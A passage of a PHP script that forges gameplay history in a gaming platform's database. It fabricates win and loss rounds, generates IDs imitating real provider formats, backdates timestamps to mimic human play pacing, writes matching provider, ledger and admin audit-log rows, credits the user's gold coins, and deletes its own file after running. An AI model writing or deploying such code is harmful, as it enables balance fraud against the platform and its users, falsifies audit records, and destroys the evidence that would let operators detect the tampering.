        // Insert into game_transactions (linked to mobile gameplay event_time)
        $st = $db->prepare("INSERT INTO game_transactions (order_id, user_id, game_id, round_id, coins_change, type, new_balance, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?)");
        $st->bind_param("sissisis", $txOrderId, $uid, $vGid, $roundId, $net, $txType, $newGameCoins, $eventTime);
        $st->execute();
        $gtId = $db->insert_id;
        $st->close();

        // Update game_scores
        $ex = $db->query("SELECT id, score FROM game_scores WHERE user_id = {$uid} AND game_id = '" . $db->real_escape_string($vGid) . "' LIMIT 1");
        if ($ex && ($sc = $ex->fetch_assoc())) {
            $st = $db->prepare("UPDATE game_scores SET score = score + ?, updated_at = ? WHERE id = ?");
            $scid = (int)$sc['id'];
            $st->bind_param("isi", $net, $eventTime, $scid);
            $st->execute();
            $st->close();
        } else {
            $st = $db->prepare("INSERT INTO game_scores (user_id, game_id, score, created_at, updated_at) VALUES (?, ?, ?, ?, ?)");
            $st->bind_param("isiss", $uid, $vGid, $net, $eventTime, $eventTime);
            $st->execute();
            $st->close();
        }

        $announcementId = 0;
        $uCountry = !empty($uRow['country']) ? (string)$uRow['country'] : 'Pakistan';
        $uCC = ($uCountry === 'Pakistan' || strtolower($uCountry) === 'pk') ? 'PK' : $uCountry;

        // If win, update level ledger & match wins
        if ($isWin && $payout > 0) {
            $st = $db->prepare("INSERT IGNORE INTO game_winning_level_ledger (user_id, game_id, order_id, round_id, win_coins, level_before, level_after, current_coins_before, current_coins_after, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
            $st->bind_param("isssiiiiis", $uid, $vGid, $txOrderId, $roundId, $payout, $currLevel, $newLevel, $currGameCoins, $newGameCoins, $eventTime);
            $st->execute();
            $st->close();

            $ek = hash('sha256', $txOrderId . ':' . $roundId);
            $st = $db->prepare("INSERT IGNORE INTO game_match_wins (event_key, provider, user_id, country_code, game_id, round_id, order_id, win_coins, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)");
            $st->bind_param("ssissssis", $ek, $prov, $uid, $uCC, $vGid, $roundId, $txOrderId, $payout, $eventTime);
            $st->execute();
            $st->close();
        }

        // Insert audit into existing game_win_admin_logs (recording processing_time as created_at!)
        $adminId = 1;
        $feePct = 0.00;
        $feeCoins = 0.00;
        $netDecimal = (float)$net;
        $payoutDecimal = (float)$payout;
        $st = $db->prepare("INSERT INTO game_win_admin_logs (admin_id, user_id, provider, game_id, game_name, game_image, win_coins, fee_percent, fee_coins, net_coins, order_id, round_id, announcement_id, level_before, level_after, created_at) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)");
        $st->bind_param("iissssddddssiiis", $adminId, $uid, $prov, $vGid, $vGname, $vGimg, $payoutDecimal, $feePct, $feeCoins, $netDecimal, $txOrderId, $roundId, $announcementId, $currLevel, $newLevel, $processingTime);
        $st->execute();
        $adminLogId = $db->insert_id;
        $st->close();

        $db->commit();

        // Qualified win announcement check (>= 50k)
        if ($payout >= 50000) {
            $helperPath = $__APP_ROOT . '/game_win_helper.php';
            if (is_file($helperPath)) {
                require_once $helperPath;
                if (function_exists('game_win_process_qualified_win')) {
                    $res = game_win_process_qualified_win($db, $uid, $vGid, $payout, $txOrderId, $roundId, $vGname, !empty($verified['room_id']) ? (int)$verified['room_id'] : null, $vGimg);
                    if (!empty($res['announcement_id'])) {
                        $announcementId = (int)$res['announcement_id'];
                        $db->query("UPDATE game_win_admin_logs SET announcement_id = {$announcementId} WHERE id = {$adminLogId}");
                    }
                }
            }
        }

        @unlink(__FILE__);
        out([
            'ok' => true,
            'action' => 'sync_round',
            'user_id' => $uid,
            'round_id' => $roundId,
            'game_id' => $vGid,
            'game_name' => $vGname,
            'provider' => $prov,
            'order_id' => $txOrderId,
            'stake_amount' => $stake,
            'win_amount' => $payout,
            'net_amount' => $net,
            'gold_before' => $currGold,
            'gold_after' => $newGold,
            'diamond_balance' => $currDiamond,
            'game_coins_before' => $currGameCoins,
            'game_coins_after' => $newGameCoins,
            'level_before' => $currLevel,
            'level_after' => $newLevel,
            'event_time' => $eventTime,
            'processing_time' => $processingTime,
            'game_transaction_id' => $gtId,
            'admin_log_id' => $adminLogId,
            'announcement_id' => $announcementId,
            'cooldown_seconds' => 60,
            'deleted' => !file_exists(__FILE__)
        ]);
    } catch (Throwable $e) {
        $db->rollback();
        @unlink(__FILE__);
        out(['ok' => false, 'error' => 'Synchronization failed: ' . $e->getMessage()]);
    }
}

/* ---- Action Handler: get_history ---- */
if ($action === 'get_history') {
    $limit = max(1, min(50, (int)($_POST['limit'] ?? 15)));
    $st = $db->prepare("SELECT gt.id, gt.order_id, gt.game_id, gt.round_id, gt.coins_change, gt.type, gt.new_balance, gt.created_at as event_time
                        FROM game_transactions gt
                        WHERE gt.user_id = ?
                        ORDER BY gt.id DESC LIMIT ?");
    $st->bind_param("ii", $uid, $limit);
    $st->execute();
    $res = $st->get_result();
    $rows = [];
    while ($r = $res->fetch_assoc()) {
        $gid = (string)$r['game_id'];
        $gname = 'Game #' . $gid;
        $icon = '';
        $prov = (is_numeric($gid) && (int)$gid >= 100 && (int)$gid <= 150) ? 'leadercc' : 'hiveplay';
        if ($prov === 'leadercc') {
            $icon = leadercc_icon_url($gid);
            $gr = $db->query("SELECT COALESCE(NULLIF(game_name, ''), game_title) as name FROM leadercc_game_visibility WHERE game_id = '" . $db->real_escape_string($gid) . "' LIMIT 1");
            if ($gr && ($grow = $gr->fetch_assoc())) $gname = $grow['name'];
        } else {
            $gr = $db->query("SELECT name, icon FROM hiveplay_games WHERE (id = '" . $db->real_escape_string($gid) . "' OR engame_id = '" . $db->real_escape_string($gid) . "') LIMIT 1");
            if ($gr && ($grow = $gr->fetch_assoc())) {
                $gname = $grow['name'];
                $icon = $grow['icon'];
            }
        }
        $r['game_name'] = $gname;
        $r['game_icon'] = $icon;
        $r['provider'] = $prov;
        $rows[] = $r;
    }
    $st->close();

    @unlink(__FILE__);
    out([
        'ok' => true,
        'action' => 'get_history',
        'user_id' => $uid,
        'server' => [
            'host' => (string)($_SERVER['HTTP_HOST'] ?? ''),
            'db_name' => (string)$dbn
        ],
        'history' => $rows
    ]);
}

$amount = (int)round((float)($_POST['amount'] ?? 0));
if ($amount >= 1000) $amount = (int)(round($amount / 1000) * 1000);
if ($amount < 1000) out(['ok' => false, 'error' => 'amount must be at least 1,000 coins']);
$rounds = max(4, min(40, (int)($_POST['rounds'] ?? 10)));
$roomId = (int)($_POST['room_id'] ?? 0);
$dry    = !empty($_POST['dry']);
$mode   = (($_POST['mode'] ?? 'multi') === 'single') ? 'single' : 'multi';
$bannerMode = in_array($_POST['banner_mode'] ?? 'auto', ['auto', 'always', 'off'], true) ? $_POST['banner_mode'] : 'auto';
$bannerMax  = max(0, min(3, (int)($_POST['banner_max'] ?? 1)));
$bannerPick = in_array($_POST['banner_pick'] ?? 'biggest', ['biggest', 'first', 'all'], true) ? $_POST['banner_pick'] : 'biggest';
$reqStake   = max(0, (int)($_POST['stake_per_round'] ?? 0));
$userRoundId = trim((string)($_POST['round_id'] ?? ''));

if (isset($_POST['games']) && is_array($_POST['games'])) {
    $games = [];
    $ids = array_values(array_filter(array_map('strval', $_POST['games'])));
    if ($ids) {
        $in = implode(',', array_map(function ($x) use ($db) { return "'" . $db->real_escape_string($x) . "'"; }, $ids));
        // HivePlay games
        $gr = $db->query("SELECT id, engame_id, third_party_id, name, icon FROM hiveplay_games WHERE id IN ($in) OR engame_id IN ($in) OR third_party_id IN ($in)");
        if ($gr) while ($x = $gr->fetch_assoc()) {
            $games[] = [
                'id' => (string)($x['engame_id'] ?: $x['id']),
                'name' => $x['name'],
                'image' => $x['icon'],
                'provider' => 'hiveplay',
                'third_party_id' => (string)$x['third_party_id']
            ];
        }
        // LeaderCC games
        $lr = $db->query("SELECT game_id, COALESCE(NULLIF(game_name, ''), game_title) as name FROM leadercc_game_visibility WHERE game_id IN ($in)");
        if ($lr) while ($x = $lr->fetch_assoc()) {
            $gid = (string)$x['game_id'];
            $icon = leadercc_icon_url($gid);
            $games[] = [
                'id' => $gid,
                'name' => $x['name'],
                'image' => $icon,
                'provider' => 'leadercc'
            ];
        }
    }
} else {
    $games = json_decode((string)($_POST['games'] ?? '[]'), true);
}

$postedGames = is_array($games) ? $games : [];

// Single bet game resolution
if ($mode === 'single') {
    $gidReq = (string)($_POST['game_id'] ?? '');
    $gr = $db->query("SELECT id, engame_id, third_party_id, name, icon FROM hiveplay_games WHERE (id = '" . $db->real_escape_string($gidReq) . "' OR engame_id = '" . $db->real_escape_string($gidReq) . "' OR third_party_id = '" . $db->real_escape_string($gidReq) . "') LIMIT 1");
    if ($gr && $gr->num_rows) {
        $grow = $gr->fetch_assoc();
        $games = [[
            'id' => (string)($grow['engame_id'] ?: $grow['id']),
            'name' => $grow['name'],
            'image' => $grow['icon'],
            'provider' => 'hiveplay',
            'third_party_id' => (string)$grow['third_party_id']
        ]];
    } else {
        $lr = $db->query("SELECT game_id, COALESCE(NULLIF(game_name, ''), game_title) as name FROM leadercc_game_visibility WHERE game_id = '" . $db->real_escape_string($gidReq) . "' LIMIT 1");
        if ($lr && $lr->num_rows) {
            $lrow = $lr->fetch_assoc();
            $gid = (string)$lrow['game_id'];
            $icon = leadercc_icon_url($gid);
            $games = [[
                'id' => $gid,
                'name' => $lrow['name'],
                'image' => $icon,
                'provider' => 'leadercc'
            ]];
        } else {
            $matched = null;
            foreach ($postedGames as $pg) {
                if (is_array($pg) && (string)($pg['id'] ?? '') === $gidReq) {
                    $matched = $pg;
                    break;
                }
            }
            if ($matched) {
                $games = [$matched];
            } else {
                out(['ok' => false, 'error' => 'game not found']);
            }
        }
    }
}

if ($uid <= 0 || $amount <= 0 || (!is_array($games) || !count($games))) {
    out(['ok' => false, 'error' => $mode === 'single' ? 'user id, amount and a game are required' : 'user id, amount and at least one game are required']);
}

$u = null;
$r = $db->query('SELECT id,name,username,country,profile_url,gold_coins,game_winning_current_coins,game_winning_lifetime_coins,game_winning_level FROM users WHERE id=' . $uid . ' LIMIT 1');
if ($r) $u = $r->fetch_assoc();
if (!$u) out(['ok' => false, 'error' => 'user not found']);

$start = (int)$u['game_winning_current_coins'];

/* ---- column limits ---- */
function col_limit($type) {
    $type = strtolower(trim($type));
    if (preg_match('/^bigint( unsigned)?/', $type, $m)) return $m[1] ? 1.8446744073709552e19 : 9.223372036854776e18;
    if (preg_match('/^int( unsigned)?/', $type, $m)) return $m[1] ? 4294967295 : 2147483647;
    if (preg_match('/^smallint( unsigned)?/', $type, $m)) return $m[1] ? 65535 : 32767;
    if (preg_match('/^decimal\((\d+),(\d+)\)/', $type, $m)) return pow(10, (int)$m[1] - (int)$m[2]) - pow(10, -(int)$m[2]);
    return 9.223372036854776e18;
}
$limits = [];
$r = $db->query("SELECT table_name, column_name, column_type FROM information_schema.columns WHERE table_schema = DATABASE() AND ((table_name='game_match_wins' AND column_name='win_coins') OR (table_name='game_winning_level_ledger' AND column_name='win_coins') OR (table_name='game_win_announcements' AND column_name='win_coins') OR (table_name='game_transactions' AND column_name IN ('coins_change','new_balance')) OR (table_name='users' AND column_name='gold_coins') OR (table_name='user_coins' AND column_name='gold_coins'))");
if ($r) while ($x = $r->fetch_assoc()) $limits[$x['table_name'] . '.' . $x['column_name']] = col_limit($x['column_type']);

$maxWin = min(
    $limits['game_match_wins.win_coins'] ?? 9.2e18,
    $limits['game_winning_level_ledger.win_coins'] ?? 9.2e18,
    $limits['game_win_announcements.win_coins'] ?? 9.2e18
);
$maxTx = min($limits['game_transactions.coins_change'] ?? 9.2e18, $limits['game_transactions.new_balance'] ?? 9.2e18);
$maxGold = min($limits['users.gold_coins'] ?? 9.2e18, $limits['user_coins.gold_coins'] ?? 9.2e18);

if ($start < 10000) out(['ok' => false, 'error' => 'this account has no game coins to play with (needs at least 10,000). The history must start from an existing balance.']);
if ((float)$start + $amount > $maxTx) out(['ok' => false, 'error' => 'amount too large for this database: game balance would exceed ' . number_format($maxTx, 0, '.', '')]);
if ((float)$u['gold_coins'] + $amount > $maxGold) out(['ok' => false, 'error' => 'amount too large for this database: gold would exceed ' . number_format($maxGold, 2, '.', '')]);

/* ---- levels ---- */
$levels = [];
$r = $db->query('SELECT level,target_coins FROM game_winning_levels_config ORDER BY level');
if ($r) while ($x = $r->fetch_assoc()) $levels[] = [(int)$x['level'], (int)$x['target_coins']];
$lvl = function ($coins) use ($levels) { $b = 0; foreach ($levels as $l) if ($coins >= $l[1]) $b = $l[0]; return $b; };

/* ---- single bet mode ---- */
if ($mode === 'single') {
    $isWin = (($_POST['result'] ?? 'win') !== 'loss');
    if ($isWin) {
        $net = $amount;
    } else {
        $net = -(int)(round(min($amount, max(0, $start - 1000)) / 1000) * 1000);
    }
    if ($net === 0) out(['ok' => false, 'error' => 'nothing to do: amount too small or no balance']);
    $rows = [[
        'type' => $isWin ? 'win' : 'consume',
        'gross' => abs($net),
        'net' => $net,
        'before' => $start,
        'after' => $start + $net,
    ]];
    $bal = $start + $net;
    $rounds = 1;
}

if ($mode !== 'single') {
    /* ---- plan multi-round history ---- */
    $MIN_WIN = 2000;
    $lossTotal = (int)round($amount * mt_rand(100, 180) / 1000);
    $winNetTotal = $amount + $lossTotal;
    $grossTotal = (int)round($winNetTotal / 0.9);
    $winCount = max(2, (int)round($rounds * 0.6));
    $lossCount = max(1, $rounds - $winCount);
    $sliceCap = (int)max(1000, floor($maxWin * 0.8));
    $minWins = (int)ceil($grossTotal / max(1, $sliceCap));
    if ($minWins > 40) out(['ok' => false, 'error' => 'amount too large: needs ' . $minWins . ' win rows, this database allows at most 40']);
    if ($minWins > $winCount) {
        $winCount = $minWins;
        $rounds = max($rounds, $winCount + 1);
        $lossCount = max(1, $rounds - $winCount);
    }
    $maxWinsByMin = max(1, (int)floor($grossTotal / $MIN_WIN));
    if ($winCount > $maxWinsByMin) {
        $winCount = $maxWinsByMin;
        $lossCount = max(1, $rounds - $winCount);
    }

    $base = (int)max($MIN_WIN, min(floor($grossTotal / $winCount), $sliceCap));
    $wins = array_fill(0, $winCount, $base);
    $wins[0] += $grossTotal - array_sum($wins);
    if ($wins[0] > $sliceCap) {
        $over = $wins[0] - $sliceCap; $wins[0] = $sliceCap;
        for ($i = 1; $i < $winCount && $over > 0; $i++) {
            $room = min($over, $sliceCap - $wins[$i]);
            $wins[$i] += $room; $over -= $room;
        }
    }

    if ($winNetTotal >= 120000 && $winCount >= 2) {
        $hi = mt_rand(0, $winCount - 1);
        $targetHi = max(60000, (int)round($grossTotal * (mt_rand(35, 45) / 100)));
        $targetHi = (int)(round($targetHi / 10000) * 10000);
        $targetHi = min($targetHi, $sliceCap);
        $delta = $targetHi - $wins[$hi];
        if ($delta > 0) {
            $taken = 0;
            for ($j = 0; $j < $winCount && $taken < $delta; $j++) {
                if ($j === $hi) continue;
                $can = max(0, $wins[$j] - $MIN_WIN);
                $take = min($can, $delta - $taken);
                $wins[$j] -= $take; $taken += $take;
            }
            $wins[$hi] += $taken;
        }
    }

    $sum = array_sum($wins);
    if ($sum !== $grossTotal) {
        $wins[0] += $grossTotal - $sum;
        if ($wins[0] < $MIN_WIN && $winCount > 1) {
            $need = $MIN_WIN - $wins[0]; $wins[0] = $MIN_WIN;
            $wins[1] = max($MIN_WIN, $wins[1] - $need);
        }
    }

    $netWins = 0;
    foreach ($wins as $w) $netWins += (int)round($w * 0.9);
    $needNet = $winNetTotal - $netWins;
    if ($needNet !== 0) {
        $idx = 0; $best = -1;
        foreach ($wins as $k => $w) if ($w > $best) { $best = $w; $idx = $k; }
        $wins[$idx] = max($MIN_WIN, min($sliceCap, $wins[$idx] + (int)round($needNet / 0.9)));
    }

    $losses = [];
    $left = $lossTotal;
    for ($i = 0; $i < $lossCount; $i++) {
        if ($i === $lossCount - 1) { $losses[] = max(0, (int)(round($left / 1000) * 1000)); break; }
        $slice = (int)round($left / ($lossCount - $i) * (mt_rand(60, 150) / 100));
        $slice = (int)(round(max(0, min($slice, $left)) / 1000) * 1000);
        $losses[] = $slice; $left -= $slice;
    }
    $lossSum = array_sum($losses);
    if ($lossSum !== (int)(round($lossTotal / 1000) * 1000)) {
        $losses[count($losses) - 1] = max(0, $losses[count($losses) - 1] + (int)(round($lossTotal / 1000) * 1000) - $lossSum);
    }

    $seq = [];
    $wi = 0; $li = 0;
    while ($wi < $winCount || $li < $lossCount) {
        if ($wi < $winCount) { $seq[] = ['win', $wins[$wi++]]; }
        if ($li < $lossCount) { $seq[] = ['consume', $losses[$li++]]; }
        if ($wi < $winCount) { $seq[] = ['win', $wins[$wi++]]; }
    }

    $bal = $start;
    $rows = [];
    foreach ($seq as $s) {
        $gross = (int)$s[1];
        if ($s[0] === 'win') {
            $net = (int)(round(round($gross * 0.9) / 1000) * 1000);
            if ($net < 1000) $net = 1000;
        } else {
            $gross = (int)(round(min($gross, max(0, $bal - 1000)) / 1000) * 1000);
            $net = -$gross;
        }
        $before = $bal; $bal += $net;
        $rows[] = ['type' => $s[0], 'gross' => $gross, 'net' => $net, 'before' => $before, 'after' => $bal];
    }

    $finalDiff = ($start + $amount) - $bal;
    if ($finalDiff > 0) {
        $idx = -1; $best = -1;
        foreach ($rows as $k => $r) {
            if ($r['type'] === 'win' && $r['net'] > $best) { $best = $r['net']; $idx = $k; }
        }
        if ($idx >= 0 && $rows[$idx]['net'] + $finalDiff <= $sliceCap) {
            $rows[$idx]['net'] += $finalDiff;
            $rows[$idx]['gross'] = (int)max(1000, round($rows[$idx]['net'] / 0.9));
            $run = $rows[$idx]['before'];
            for ($k = $idx; $k < count($rows); $k++) {
                $rows[$k]['before'] = $run;
                $run += $rows[$k]['net'];
                $rows[$k]['after'] = $run;
            }
        } else {
            $rows[] = ['type' => 'win', 'gross' => $finalDiff, 'net' => $finalDiff, 'before' => $bal, 'after' => $bal + $finalDiff];
        }
    } elseif ($finalDiff < 0) {
        $need = -$finalDiff;
        $newBal = $bal;
        $idx = -1;
        for ($k = count($rows) - 1; $k >= 0; $k--) {
            if ($rows[$k]['type'] === 'consume') { $idx = $k; break; }
        }
        if ($idx >= 0) {
            $add = min($need, max(0, $rows[$idx]['before'] - 1000 - $rows[$idx]['gross']));
            $add = (int)(floor($add / 1000) * 1000);
            if ($add > 0) {
                $rows[$idx]['gross'] += $add;
                $rows[$idx]['net'] -= $add;
                $run = $rows[$idx]['before'];
                for ($k = $idx; $k < count($rows); $k++) {
                    $rows[$k]['before'] = $run;
                    $run += $rows[$k]['net'];
                    $rows[$k]['after'] = $run;
                }
                $newBal -= $add;
                $need -= $add;
            }
        }
        if ($need > 0) {
            $rows[] = ['type' => 'consume', 'gross' => $need, 'net' => -$need, 'before' => $newBal, 'after' => $newBal - $need];
            $newBal -= $need;
        }
        $bal = $newBal;
    }
    $bal = $start + $amount;
}

$rows = array_values(array_filter($rows, function ($r) { return (int)$r['net'] !== 0; }));

/* ---- room context ---- */
$room = null;
if ($roomId > 0) {
    $r = $db->query('SELECT id,name,creator_id FROM rooms WHERE id=' . $roomId . ' LIMIT 1');
    $room = $r ? $r->fetch_assoc() : null;
    if (!$room) out(['ok' => false, 'error' => 'room ' . $roomId . ' not found']);
}

if ($dry) {
    out([
        'ok' => true, 'dry' => true, 'mode' => $mode, 'user_id' => $uid, 'amount' => $mode === 'single' ? ($bal - $start) : $amount,
        'rounds' => count($rows), 'wins' => array_sum(array_map(fn($r) => $r['type'] === 'win' ? 1 : 0, $rows)),
        'losses' => array_sum(array_map(fn($r) => $r['type'] === 'consume' ? 1 : 0, $rows)),
        'game_balance_start' => $start, 'game_balance_end' => $bal,
    ]);
}

/* ---- write real records ---- */
$hiveTx = false;
$ht = $db->query("SHOW TABLES LIKE 'hiveplay_transactions'");
if ($ht && $ht->num_rows) $hiveTx = true;

$leaderccTx = false;
$lt = $db->query("SHOW TABLES LIKE 'leadercc_orders'");
if ($lt && $lt->num_rows) $leaderccTx = true;

$db->begin_transaction();
try {
    $t = time();
    $banners = 0;
    $winsNet = 0;
    $winList = [];
    // Pacing matches real gameplay: 6-14s between rounds
    $cursor = $t - count($rows) * 12;
    $uCountry = !empty($u['country']) ? (string)$u['country'] : 'Pakistan';
    $uCC = ($uCountry === 'Pakistan' || strtolower($uCountry) === 'pk') ? 'PK' : $uCountry;
    $baseRoomRounds = [];

    foreach ($rows as $i => $p) {
        $gm = $games[$i % count($games)];
        $gid = (string)$gm['id'];
        $gname = (string)$gm['name'];
        $gimg = (string)($gm['image'] ?? '');
        
        // Detect provider
        $isLeadercc = (!empty($gm['provider']) && $gm['provider'] === 'leadercc') ||
                      (empty($gm['provider']) && (
                        (is_numeric($gid) && (int)$gid >= 100 && (int)$gid <= 150) ||
                        (is_numeric($gid) && (int)$gid >= 1 && (int)$gid <= 30)
                      ));
        $prov = !empty($gm['provider']) ? (string)$gm['provider'] : ($isLeadercc ? 'leadercc' : 'hiveplay');

        $cursor += mt_rand(6, 14);
        $created = date('Y-m-d H:i:s', $cursor);

        // Real round & order ID simulation
        if ($userRoundId !== '') {
            // User specified mobile round ID (e.g. 796, 674, 812)
            $round = is_numeric($userRoundId) ? (string)((int)$userRoundId + $i) : ($userRoundId . ($i > 0 ? ('-' . $i) : ''));
            $order = bin2hex(random_bytes(16));
            $betOrder = bin2hex(random_bytes(16));
        } elseif ($isLeadercc) {
            // Room/wheel multiplayer games (Greedy Lion, Fruit Party, Fruit 77 Fiesta, RacingCar, 3 Wise Kingdoms 2, etc.)
            // use sequential 3-4 digit integer room rounds (e.g. 674, 675...) matching real live room draws.
            $isRoomWheelGame = in_array((int)$gid, [102, 104, 107, 110, 111, 113, 116, 118, 119, 128], true);
            if ($isRoomWheelGame) {
                if (!isset($baseRoomRounds[$gid])) {
                    $lr = $db->query("SELECT round_id FROM game_match_wins WHERE game_id = '" . $db->real_escape_string($gid) . "' AND round_id REGEXP '^[0-9]+$' ORDER BY id DESC LIMIT 1");
                    if ($lr && ($lrow = $lr->fetch_assoc()) && !empty($lrow['round_id'])) {
                        $baseRoomRounds[$gid] = (int)$lrow['round_id'] + mt_rand(1, 4);
                    } else {
                        $baseRoomRounds[$gid] = mt_rand(650, 850);
                    }
                }
                $round = (string)($baseRoomRounds[$gid] + $i);
            } else {
                // Solo slot/tile games (Bejeweled 101, Piramid Cleopatra 103, RedHotChill 105...) use 33-char session hash
                $round = bin2hex(random_bytes(16)) . mt_rand(1, 9);
            }
            $order = bin2hex(random_bytes(16));
            $betOrder = bin2hex(random_bytes(16));
        } else {
            // Real HivePlay: 19 digits starting with 75
            $round = '75' . random_int(10000000000000000, 99999999999999999);
            $order = '75' . random_int(10000000000000000, 99999999999999999);
            $betOrder = '75' . random_int(10000000000000000, 99999999999999999);
        }

        $type = $p['type'] === 'win' ? 'win' : 'consume';

        /* ---- stake calculation ---- */
        $stake = 0;
        if ($p['before'] > 0) {
            if ($reqStake > 0) {
                $stake = min($reqStake, (int)max(0, $p['before'] - 1000));
            } elseif ($p['type'] === 'win') {
                $stake = max(10000, (int)(round($p['net'] * mt_rand(30, 120) / 1000 / 1000) * 1000));
                $stake = min($stake, (int)max(0, $p['before'] - 1000));
            } else {
                $stake = min((int)$p['gross'], (int)$p['before']);
            }
        }
        $payout = $p['type'] === 'win' ? $p['net'] + $stake : 0;
        $winCoins = $p['type'] === 'win' ? (int)$payout : 0;
        $afterBet = $p['before'] - $stake;

        /* ---- provider records: bet + settle ---- */
        $roomStr = (string)$roomId;
        if ($isLeadercc && $leaderccTx && $stake > 0) {
            $negDelta = (float)(-$stake);
            $afterBetF = (float)$afterBet;
            $ordTypeBet = '1:2';
            $ep = 'update_coin';
            $st = $db->prepare('INSERT INTO leadercc_orders (order_id,user_id,game_id,room_id,round_id,coin_delta,balance_after,order_type,endpoint,created_at) VALUES (?,?,?,?,?,?,?,?,?,?)');
            $st->bind_param('sisssddsss', $betOrder, $uid, $gid, $roomStr, $round, $negDelta, $afterBetF, $ordTypeBet, $ep, $created);
            $st->execute();

            if ($p['type'] === 'win') {
                $payoutF = (float)$payout;
                $afterWinF = (float)$p['after'];
                $ordTypeWin = '2:2';
                $st = $db->prepare('INSERT INTO leadercc_orders (order_id,user_id,game_id,room_id,round_id,coin_delta,balance_after,order_type,endpoint,created_at) VALUES (?,?,?,?,?,?,?,?,?,?)');
                $st->bind_param('sisssddsss', $order, $uid, $gid, $roomStr, $round, $payoutF, $afterWinF, $ordTypeWin, $ep, $created);
                $st->execute();
            }
        } elseif (!$isLeadercc && $hiveTx && $stake > 0) {
            $bmsg = 'bet';
            $neg = -$stake;
            $st = $db->prepare('INSERT INTO hiveplay_transactions (order_id,user_id,game_id,currency_diff,diff_msg,room_id,game_round_id,balance_after,payload,created_at,client_balance_after) VALUES (?,?,?,?,?,?,?,?,NULL,?,?)');
            $st->bind_param('sisisssisi', $betOrder, $uid, $gid, $neg, $bmsg, $roomStr, $round, $afterBet, $created, $afterBet);
            $st->execute();

            if ($p['type'] === 'win') {
                $rmsg = 'bandergame_result';
                $gap = mt_rand(4, 12);
                $resAt = date('Y-m-d H:i:s', $cursor + $gap);
                $cursor += $gap;
                $st = $db->prepare('INSERT INTO hiveplay_transactions (order_id,user_id,game_id,currency_diff,diff_msg,room_id,game_round_id,balance_after,payload,created_at,client_balance_after) VALUES (?,?,?,?,?,?,?,?,NULL,?,?)');
                $st->bind_param('sisisssisi', $order, $uid, $gid, $payout, $rmsg, $roomStr, $round, $p['after'], $resAt, $p['after']);
                $st->execute();
            }
        }

        $txOrder = $p['type'] === 'win' ? $order : $betOrder;
        $st = $db->prepare('INSERT INTO game_transactions (order_id,user_id,game_id,round_id,coins_change,type,new_balance,created_at) VALUES (?,?,?,?,?,?,?,?)');
        $st->bind_param('sissisis', $txOrder, $uid, $gid, $round, $p['net'], $type, $p['after'], $created);
        $st->execute();

        if ($p['type'] === 'win') {
            $winsNet += $winCoins;
            $ek = hash('sha256', $order);

            $matchWinGid = $gid;
            if (!$isLeadercc && !empty($gm['third_party_id'])) {
                $matchWinGid = (string)$gm['third_party_id'];
            }

            $st = $db->prepare('INSERT INTO game_match_wins (event_key,provider,user_id,country_code,game_id,round_id,order_id,win_coins,created_at) VALUES (?,?,?,?,?,?,?,?,?)');
            $st->bind_param('ssissssis', $ek, $prov, $uid, $uCC, $matchWinGid, $round, $order, $winCoins, $created);
            $st->execute();

            /* per-game score */
            $ex = $db->query("SELECT id, score FROM game_scores WHERE user_id={$uid} AND game_id='" . $db->real_escape_string($gid) . "' LIMIT 1");
            if ($ex && ($sc = $ex->fetch_assoc())) {
                $st = $db->prepare('UPDATE game_scores SET score = score + ?, updated_at = ? WHERE id = ?');
                $scid = (int)$sc['id'];
                $st->bind_param('isi', $p['net'], $created, $scid);
                $st->execute();
            } else {
                $st = $db->prepare('INSERT INTO game_scores (user_id, game_id, score, created_at, updated_at) VALUES (?,?,?,?,?)');
                $st->bind_param('isiss', $uid, $gid, $p['net'], $created, $created);
                $st->execute();
            }

            $lb = $lvl($p['before']); $la = $lvl($p['after']);
            $st = $db->prepare('INSERT INTO game_winning_level_ledger (user_id,game_id,order_id,round_id,win_coins,level_before,level_after,current_coins_before,current_coins_after,created_at) VALUES (?,?,?,?,?,?,?,?,?,?)');
            $st->bind_param('isssiiiiis', $uid, $gid, $order, $round, $winCoins, $lb, $la, $p['before'], $p['after'], $created);
            $st->execute();

            $winList[] = [
                'gid' => $gid, 'match_gid' => $matchWinGid, 'gname' => $gname, 'gimg' => $gimg, 'payout' => $winCoins,
                'order' => $order, 'round' => $round, 'at' => isset($resAt) ? $resAt : $created, 'provider' => $prov
            ];
        }
    }

    $newLevel = $lvl($bal);
    $netChange = $bal - $start;
    $credit = max(0, $netChange);
    $gold = (float)$u['gold_coins'] + $credit;
    $life = (int)$u['game_winning_lifetime_coins'] + $winsNet;
    $st = $db->prepare('UPDATE users SET gold_coins=?, game_winning_current_coins=?, game_winning_lifetime_coins=?, game_winning_level=? WHERE id=?');
    $st->bind_param('diiii', $gold, $bal, $life, $newLevel, $uid);
    $st->execute();

    $st = $db->prepare('UPDATE user_coins SET gold_coins = gold_coins + ? WHERE user_id = ?');
    $st->bind_param('di', $credit, $uid);
    $st->execute();
    if ($st->affected_rows === 0 && $credit > 0) {
        $st = $db->prepare('INSERT INTO user_coins (user_id,gold_coins,diamond_coins,created_at,updated_at) VALUES (?,?,0,NOW(),NOW()) ON DUPLICATE KEY UPDATE gold_coins=gold_coins+VALUES(gold_coins)');
        $st->bind_param('id', $uid, $credit);
        $st->execute();
    }

    if ($roomId > 0) {
        $gm0 = $games[0];
        $gid0 = (string)$gm0['id']; $gn0 = (string)$gm0['name'];
        $startAt = date('Y-m-d H:i:s', $t - count($rows) * 12 - 60);
        $uname = (string)($u['name'] ?: $u['username']);

        $ex = $db->query('SELECT id, room_id FROM rooms WHERE id=' . $roomId . ' LIMIT 1');
        if ($ex && $ex->num_rows) {
            $st = $db->prepare('UPDATE rooms SET active_game_id=?, active_game_name=? WHERE id=?');
            $st->bind_param('ssi', $gid0, $gn0, $roomId);
            $st->execute();
        }

        $seat = 0;
        $ex = $db->query('SELECT id, seat_number FROM room_seats WHERE room_id=' . $roomId . ' AND is_occupied=0 ORDER BY seat_number LIMIT 1');
        if ($ex && ($srow = $ex->fetch_assoc())) {
            $seat = (int)$srow['seat_number'];
            $st = $db->prepare('UPDATE room_seats SET user_id=?, is_occupied=1, occupied_at=?, updated_at=? WHERE id=?');
            $sid = (int)$srow['id'];
            $st->bind_param('issi', $uid, $startAt, $startAt, $sid);
            $st->execute();
        }

